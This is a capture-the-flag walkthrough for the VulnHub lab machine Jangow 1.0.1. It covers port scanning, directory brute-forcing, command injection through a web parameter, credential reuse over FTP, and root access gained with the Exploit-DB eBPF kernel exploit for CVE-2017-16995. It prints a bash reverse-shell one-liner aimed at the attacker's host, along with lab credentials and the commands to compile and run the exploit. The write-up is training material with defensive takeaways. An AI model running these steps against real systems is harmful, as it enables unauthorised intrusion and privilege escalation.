# Jangow: 1.0.1 — CTF Walkthrough
 
> **Platform:** VulnHub
> **Target:** Jangow: 1.0.1
> **Difficulty:** Easy
> **Main topics:** Network Enumeration, Web Enumeration, Credential Discovery, Remote Code Execution, FTP, Linux Privilege Escalation
> **Goal:** Obtain initial access to the system, escalate privileges to `root`, and capture the final flag.
 
---
 
## Table of Contents
 
1. [Reconnaissance](#1-reconnaissance)
   - 1.1 Discovering the target machine
   - 1.2 Port scanning and service identification
2. [Web Resource Enumeration](#2-web-resource-enumeration)
   - 2.1 Searching for web directories
   - 2.2 Exploring the web application
   - 2.3 Discovering Remote Code Execution
   - 2.4 Testing for a Reverse Shell
3. [Credential Discovery and System Analysis](#3-credential-discovery-and-system-analysis)
   - 3.1 Analyzing configuration files
   - 3.2 Testing FTP authentication
   - 3.3 Determining the kernel version
   - 3.4 Searching for a potential vulnerability
4. [Obtaining Initial Access](#4-obtaining-initial-access)
   - 4.1 Logging into the system
   - 4.2 Checking the home directory
   - 4.3 Obtaining the User Flag
5. [Analysis of Privilege Escalation Options](#5-analysis-of-privilege-escalation-options)
6. [Privilege Escalation](#6-privilege-escalation)
   - 6.1 Analyzing the kernel configuration
   - 6.2 Preparing the exploit
   - 6.3 Working around the special-character input issue
   - 6.4 Obtaining root access
7. [Obtaining the Root Flag](#7-obtaining-the-root-flag)
8. [Attack Chain Summary](#8-attack-chain-summary)
9. [Skills and Tools Demonstrated](#9-skills-and-tools-demonstrated)
10. [Conclusion](#10-conclusion)
 
---
 
## 1. Reconnaissance
 
### 1.1 Discovering the target machine
 
To discover active devices on the local virtual network, let's use the `netdiscover` utility.
 
```bash
sudo netdiscover -r 192.168.56.0/24
```
 
**Result:**
 
The target machine was found at the following IP address:
 
```text
Target IP: 192.168.56.118
```
 
> **Note:** The IP addresses of the attacking and target machines may differ depending on the virtual network configuration. In this scenario, Kali Linux uses the address `192.168.56.108`, and the target machine uses `192.168.56.118`.
 
### 1.2 Port scanning and service identification
 
To identify open TCP ports, determine service versions, and run the default NSE scripts, let's perform a full Nmap scan.
 
```bash
sudo nmap -sC -sV -p- 192.168.56.118
```
 
![Nmap scan result](./src/nmap.png)
 
**Scan results:**
 
```text
21/tcp open  ftp     vsftpd 3.0.3
80/tcp open  http    Apache httpd 2.4.18
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-ls: Volume /
| SIZE  TIME              FILENAME
| -     2021-06-10 18:05  site/
|_
|_http-title: Index of /
MAC Address: 08:00:27:82:98:DF (Oracle VirtualBox virtual NIC)
Service Info: Host: 127.0.0.1; OS: Unix
```
 
**Analysis of the results:**
 
Two open TCP ports were found:
 
- `21/tcp` — FTP, vsftpd 3.0.3 service.
- `80/tcp` — HTTP, Apache 2.4.18 web server on Ubuntu.
 
The presence of FTP and HTTP sets the two main directions for further investigation: checking the web resource and analyzing the FTP authentication possibilities.
 
---
 
## 2. Web Resource Enumeration
 
### 2.1 Searching for web directories
 
To search for available directories and files on the web server, let's use `gobuster`.
 
```bash
gobuster dir -u http://192.168.56.118/ -w /usr/share/wordlists/dirb/common.txt
```
 
**Result:** the following directories were found:
 
```text
/.backup
/site
```
 
![Gobuster result](./src/gobuster.png)
 
Let's navigate to the discovered `.backup` directory.
 
![Contents of .backup](./src/backup.png)
 
**Result:** the file contains credentials for connecting to a database:
 
```text
$servername = "localhost";
$database = "jangow01";
$username = "jangow01";
$password = "abygurl69";
```
 
Let's save the found credentials for further verification.
 
Next, let's explore the contents of the `/site` directory.
 
```bash
dirb http://192.168.56.118:80/site/
```
 
**Result:**
 
```text
DIRECTORY: http://192.168.56.118:80/site/assets/
==> DIRECTORY: http://192.168.56.118:80/site/css/
+ http://192.168.56.118:80/site/index.html (CODE:200|SIZE:10190)
==> DIRECTORY: http://192.168.56.118:80/site/js/
==> DIRECTORY: http://192.168.56.118:80/site/wordpress/
```
 
The scan also revealed that some directories have Directory Listing enabled.
 
The `/site/wordpress/` directory stands out in particular. To explore it further, let's run `dirb` while checking for common file extensions:
 
```bash
dirb http://192.168.56.118:80/site/wordpress/ -X .txt,.js,.php
```
 
![Result of file search in WordPress](./src/dirbconfigfound.png)
 
### 2.2 Exploring the web application
 
While browsing the main `/site` page, a suspicious link was found in the page header with a parameter that could be used to pass additional values.
 
![Main page](./src/mainpage.png)
 
Let's follow the discovered link `/burca` and check its functionality.
 
![Burca page](./src/buscarempty.png)
 
### 2.3 Discovering Remote Code Execution
 
Let's try passing the `id` command through the page parameter.
 
![Executing the id command](./src/id.png)
 
**Result:**
 
The server returned:
 
```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
 
The response confirms that it's possible to execute system commands as the `www-data` user.
 
Thus, a **Remote Code Execution (RCE)** vulnerability was found in the web application.
 
It's important to note that command execution happens in the context of the web server account, not a privileged `root` user.
 
### 2.4 Testing for a Reverse Shell
 
To obtain an interactive shell, let's test whether a Reverse Shell can be used.
 
As a reference, let's use the [Reverse Shell Cheat Sheet by PentestMonkey](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet).
 
![Reverse Shell example](./src/revshell.png)
 
On Kali Linux, let's set up a listener on port `4444`, then try sending a reverse shell command through the web interface:
 
```bash
bash -c 'bash -i >& /dev/tcp/192.168.56.108/4444 0>&1'
```
 
**Result:**
 
The web server returns a blank page, but no reverse connection is established.
 
So, within this check, it wasn't possible to get an interactive shell through a Reverse Shell. At the same time, the ability to execute individual commands through the HTTP interface has been confirmed.
 
---
 
## 3. Credential Discovery and System Analysis
 
### 3.1 Analyzing configuration files
 
Let's return to the previously found `/site/wordpress/` directory.
 
While exploring the web resource, a configuration file `config.php` was found, containing database connection parameters.
 
![config.php file](./src/desafio02.png)
 
![config.php contents](./src/configphp.png)
 
**Result:** another set of credentials was found:
 
```text
$servername = "localhost";
$database = "desafio02";
$username = "desafio02";
$password = "abygurl69";
```
 
So, two sets of credentials have been obtained:
 
| Database | User | Password |
|---|---|---|
| jangow01 | jangow01 | abygurl69 |
| desafio02 | desafio02 | abygurl69 |
 
The fact that the same password is used for different accounts may indicate credential reuse. Let's check whether they can be used to access other services.
 
### 3.2 Testing FTP authentication
 
First, let's test FTP authentication using the `desafio02` credentials.
 
```bash
ftp 192.168.56.118
```
 
```text
login: desafio02
password: abygurl69
```
 
**Result:** authentication failed.
 
```text
Login failed
```
 
Next, let's try the `jangow01` credentials found in the `.backup` file.
 
```bash
ftp 192.168.56.118
```
 
```text
login: jangow01
password: abygurl69
```
 
**Result:** authentication succeeded.
 
![Successful FTP connection](./src/ftp.png)
 
So, the `jangow01` credentials allow authentication on the FTP server.
 
> **Note:** successful FTP authentication confirms access to the file service, but by itself does not mean obtaining an interactive command shell.
 
### 3.3 Determining the operating system and kernel version
 
To determine the Linux kernel version, let's use the previously discovered command execution mechanism in the web application.
 
Let's run:
 
```bash
uname -a
```
 
![uname -a result](./src/uname-a.png)
 
**Obtained information:**
 
```text
Operating System: Ubuntu 16.04
Kernel: 4.4.0-31-generic
Architecture: x86_64
```
 
This information is important for further searching of potential local kernel vulnerabilities.
 
### 3.4 Searching for a potential kernel vulnerability
 
Given the discovered kernel version, let's search for corresponding exploits on [Exploit-DB](https://www.exploit-db.com/exploits/45010).
 
![Exploit-DB](./src/exploitdb.png)
 
A PoC with the following characteristics was found:
 
```text
EDB-ID: 45010
CVE: CVE-2017-16995
Description: Linux Kernel eBPF Local Privilege Escalation
```
 
The found exploit is related to a local vulnerability in the Linux kernel's eBPF mechanism, which could allow an unprivileged user to escalate their privileges.
 
The PoC description lists Ubuntu 16.04 with kernel `4.4.0-31-generic` among the tested configurations.
 
This makes the exploit potentially compatible with the system under study and sets the direction for further analysis.
 
---
 
## 4. Obtaining Initial Access
 
### 4.1 Logging into the system
 
After successful FTP authentication, let's check whether the same credentials can be used to log in locally to the target machine.
 
Let's use:
 
```text
Username: jangow01
Password: abygurl69
```
 
![Logging into Jangow](./src/jangowLoginOnMachine.png)
 
**Result:** successfully logged into the system as user `jangow01`.
 
So, local access to the target Linux system has been obtained.
 
### 4.2 Checking the home directory
 
After logging in, let's check the contents of the home directory and look for the previously uploaded exploit.
 
```bash
ls -la
```
 
![Checking files in the home directory](./src/lslaJangow01.png)
 
The file `45010.c`, previously uploaded via FTP, was found in the home directory.
 
This confirms that the file was successfully transferred to the target machine.
 
### 4.3 Obtaining the User Flag
 
A file named `user.txt` was also found in the home directory.
 
Let's view its contents:
 
```bash
cat user.txt
```
 
![user.txt contents](./src/usertxt.png)
 
**Result:** the first flag — the User Flag — was obtained.
 
At this stage we have a local shell for user `jangow01`, which allows us to move on to analyzing privilege escalation options.
 
---
 
## 5.
 
---
 
## 6. Privilege Escalation
 
### 6.1 Analyzing the kernel configuration
 
To check whether the eBPF mechanism is available, let's examine the kernel configuration parameters.
 
Among the parameters checked:
 
```text
CONFIG_BPF=y
CONFIG_BPF_SYSCALL=y
CONFIG_BPF_JIT=y
CONFIG_BPF_EVENTS=y
```
 
Let's also check the system parameter:
 
```bash
cat /proc/sys/kernel/unprivileged_bpf_disabled
```
 
Value obtained:
 
```text
0
```
 
This means that the restriction on unprivileged BPF usage via this system parameter is not enabled.
 
**Analysis:**
 
The results obtained indicate that BPF support is present in the kernel configuration and that there's no corresponding restriction via `unprivileged_bpf_disabled`.
 
However, these parameters alone do not prove that CVE-2017-16995 is exploitable. Final confirmation requires taking installed security patches and other system restrictions into account.
 
### 6.2 Preparing the exploit
 
For further testing, let's use the found PoC `45010.c`, which was uploaded to user `jangow01`'s home directory via FTP.
 
![Uploading the exploit via FTP](./src/putExploit.png)
 
Let's verify the file is present:
 
```bash
ls -la 45010.c
```
 
![Checking the file 45010.c](./src/lslaJangow01.png)
 
**Result:** the file `45010.c` is present in the user's home directory.
 
Let's also check information about the installed kernel package:
 
```text
linux-image-4.4.0-31-generic
Version: 4.4.0-31.50
Architecture: amd64
```
 
The information obtained matches the environment for which the PoC author stated compatibility.
 
Let's compile the exploit and grant it execute permission:
 
```sh
gcc 45010.c -o exploit
chmod +x exploit
```
 
### 6.3 Working around the special-character input issue
 
While working in the Jangow console, an issue arose with entering the special characters `/` and `\`.
 
Changing the keyboard layout did not fix the issue. To work around this limitation, the `awk` command was used, which generates the `/` character from its decimal ASCII code — `47`.
 
Let's create a variable containing the needed character:
 
```bash
S=$(awk 'BEGIN{printf "%c",47}')
```
 
![Working around the special-character input issue](./src/slashProblem.png)
 
This method allows working around the character input issue without changing the system keyboard layout and without obtaining additional privileges.
 
### 6.4 Obtaining root access
 
Let's run the compiled exploit with the command:
 
```sh
."${S}exploit"
```
 
**Result:** a shell with superuser privileges was obtained.
 
![Verifying root access](./src/rootaccess.png)
 
Let's check the current execution context:
 
```bash
id
whoami
```
 
Expected result confirming successful acquisition of root privileges:
 
```text
uid=0(root) gid=0(root)
root
```
 
So, root access to the target system was obtained through a local Linux kernel vulnerability.
 
> **Note:** this privilege escalation vector is related to CVE-2017-16995. It should not be confused with privilege escalation via sudo or SUID binaries.
 
---
 
## 7. Obtaining the Root Flag
 
After obtaining root access, let's navigate to the superuser's home directory.
 
Target file:
 
```text
/root/proof.txt
```
 
Let's view its contents:
 
```bash
cat /root/proof.txt
```
 
![proof.txt contents](./src/prooftxt.png)
 
**Result:** the final flag, `proof.txt`, was obtained, confirming the machine was completed and root access achieved.
 
---
 
## 8. Attack Chain Summary
 
**Key compromise path:**
 
1. **Reconnaissance:** discovering the target machine using `netdiscover`.
2. **Port Scanning:** discovering FTP and HTTP services using Nmap.
3. **Web Enumeration:** searching for hidden directories and files using Gobuster and Dirb.
4. **Credential Discovery:** finding credentials in `.backup` and the `config.php` configuration file.
5. **Remote Code Execution:** discovering the ability to execute commands as `www-data` through the web application.
6. **Credential Reuse:** successful FTP authentication with the `jangow01` credentials.
7. **Initial Access:** obtaining local access to the system as user `jangow01`.
8. **User Flag:** obtaining the first flag.
9. **Vulnerability Analysis:** discovering a potentially vulnerable Linux kernel and analyzing eBPF support.
10. **Privilege Escalation:** using the PoC related to CVE-2017-16995.
11. **Root Access:** obtaining superuser privileges.
12. **Root Flag:** obtaining the final flag, `proof.txt`.
 
---
 
## 9. Skills and Tools Demonstrated
 
### 9.1 Skills Demonstrated
 
- Network Discovery and Network Enumeration.
- TCP Port Scanning and Service Enumeration.
- Web Directory Enumeration.
- Analysis of web applications and configuration files.
- Discovering Remote Code Execution.
- Credential Discovery and Credential Reuse.
- FTP Enumeration and Authentication Testing.
- Linux System Enumeration.
- Analysis of Linux kernel versions.
- Analysis of eBPF configuration.
- Linux Privilege Escalation.
- Analysis of local kernel vulnerabilities.
 
### 9.2 Tools Used
 
| Tool | Purpose |
|---|---|
| netdiscover | Discovering active hosts on the local network |
| Nmap | Port scanning and service identification |
| Gobuster | Brute-forcing web directories |
| Dirb | Searching for directories and files |
| FTP Client | Testing FTP authentication and transferring files |
| Exploit-DB | Searching for known exploits |
| GCC | Compiling C code |
| awk | Generating special characters |
| Linux Shell | Executing commands and system diagnostics |
 
---
 
## 10. Conclusion
 
In the course of completing Jangow: 1.0.1, a full compromise chain for a Linux system was explored, covering network reconnaissance, web application enumeration, credential discovery, obtaining local access, and privilege escalation.
 
The main stages of the compromise were:
 
- Discovering available network services and web directories.
- Discovering configuration files containing sensitive credentials.
- Discovering a Remote Code Execution vulnerability in the web application.
- Reusing credentials to access FTP and log in locally.
- Discovering a potential Linux kernel vulnerability, CVE-2017-16995.
- Obtaining root access through a local privilege escalation mechanism.
 
### Key Security Takeaways
 
- Configuration files containing credentials should not be accessible through the web server.
- Passwords should not be reused across different accounts and services.
- Web application input parameters must undergo proper validation and secure handling.
- Kernel updates and security patches should be applied in a timely manner.
- The ability of unprivileged users to use dangerous kernel mechanisms should be restricted.
 
---
 
**Platform:** VulnHub
**Machine:** Jangow: 1.0.1
**Status:** Completed
**Result:** Root Access Obtained